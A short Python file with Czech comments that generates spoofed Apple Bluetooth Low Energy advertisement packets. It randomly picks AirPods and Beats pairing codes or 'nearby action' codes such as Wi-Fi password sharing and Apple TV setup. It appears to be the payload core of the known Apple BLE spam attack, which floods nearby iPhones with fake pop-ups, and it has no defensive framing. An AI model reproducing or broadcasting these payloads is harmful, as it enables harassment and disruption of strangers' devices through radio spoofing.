import random

def zarizeni():
    b = [
        b'\x14 ',  # AirPods Pro (2. generace)
        b'\x0e ',  # AirPods Pro (1. generace)
        b'\x02 ',  # AirPods (1. a 2. generace)
        b'\x13 ',  # AirPods (3. generace)
        b'\x0f ',  # AirPods Max
        b'\n ',  # AirPods Max (alternativní varianta / barva, \x0a)
        b'\x05 ',  # BeatsX
        b'\x06 ',  # Powerbeats3
        b'\x0b ',  # Powerbeats Pro
        b'\x10 ',  # Beats Flex
        b'\x11 ',  # Beats Studio Buds
        b'\x12 ',  # Beats Fit Pro
        b'\x03 ',  # Powerbeats
        b'\x09 ',  # Beats Studio3
        b'\x17 ',  # Beats Studio Pro
    ]
    choice = random.choice(b)
    a_choice = (
            b'\x1e\xffL\x00\x07\x19\x07'
            + choice
            + b'u\xaa0\x01\x00\x00E\x12\x12\x12\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'
    )
    return a_choice

def akce():
    ac = [
        b'\x27',  # Apple TV Setup
        b'\x04',  # Wi-Fi Password Sharing
        b'\x09',  # AirDrop
        b'\x02',  # iOS Setup (Nový iPhone)
        b'\x0b',  # Apple Watch Setup
        b'\x06',  # HomePod Setup
        b'\x13',  # Apple TV Keyboard
        b'\x2b',  # HomeKit Setup
    ]
    choice = random.choice(ac)
    tag = random.randbytes(3)

    p = b'\x02\x01\x06\x0a\xffL\x00\x0f\x05\xc1' + choice + tag
    return p

def random_akce():
    moznost = [zarizeni(), akce()]
    funkce = random.choice(moznost)
    return funkce